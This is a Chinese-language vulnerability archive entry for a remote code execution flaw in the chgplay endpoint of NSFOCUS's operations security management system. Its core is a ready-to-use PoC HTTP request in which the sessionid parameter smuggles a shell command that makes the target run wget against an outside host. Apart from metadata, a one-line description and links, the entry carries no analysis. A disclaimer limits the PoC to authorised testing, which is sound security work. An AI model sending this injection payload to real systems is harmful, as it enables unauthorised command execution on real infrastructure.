---
title: 绿盟运维安全管理系统 chgplay 远程代码执行漏洞
cve: ''
severity: 高危
type: 远程代码执行
vendor: 绿盟
product: 绿盟运维安全管理系统
published: '2025-11-05'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1985902805122158592
biupoc_url: https://poc.biu.life/ti/kCm2hVbtMIMhaRbVXMT8JBS0ryJlMOGHJQoN2kt_McTnY2bGaku9-piXxp8u0itbCvHRUI-STMCDCzqDFLwiSr4SCRXXArGCS9VD5LI-KxQUjvfKfSVVEfn9
references:
- https://www.gm7.org/archives/22490
- https://www.ddpoc.com/DVB-2023-5366.html
- https://bbs.decoyit.com/thread-591-1-1.html
- https://avd.aliyun.com/detail?id=AVD-2024-1706899
- https://github.com/passwa11/2023Hvv_
- https://www.zhousa.com/archives/61235.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://zhuanlan.zhihu.com/p/4249525215
---

# 绿盟运维安全管理系统 chgplay 远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kCm2hVbtMIMhaRbVXMT8JBS0ryJlMOGHJQoN2kt_McTnY2bGaku9-piXxp8u0itbCvHRUI-STMCDCzqDFLwiSr4SCRXXArGCS9VD5LI-KxQUjvfKfSVVEfn9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：远程代码执行
- **影响产品**：绿盟运维安全管理系统
- **收录日期**：2025-11-05
- **PoC 状态**：Public

## 描述

绿盟运维安全管理系统 chgplay 远程代码执行漏洞

## PoC

```http
GET /webconf/log/chgplay?cat=espc&sid=7473a85e535405e7bd991cb82b2f134c&status=charset&speed=10&sessionid=%3Bwget+http%3A%2F%2F10.11.12.24%3A8080%2FU1c2d98aa5ae03289.aF168a5a%3B HTTP/1.1
Host:
```

独立文件：[`pocs/2025/2025_绿盟运维安全管理系统-chgplay-远程代码执行漏洞.http`](../../pocs/2025/2025_绿盟运维安全管理系统-chgplay-远程代码执行漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1985902805122158592
- https://www.gm7.org/archives/22490
- https://www.ddpoc.com/DVB-2023-5366.html
- https://bbs.decoyit.com/thread-591-1-1.html
- https://avd.aliyun.com/detail?id=AVD-2024-1706899
- https://github.com/passwa11/2023Hvv_
- https://www.zhousa.com/archives/61235.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://zhuanlan.zhihu.com/p/4249525215
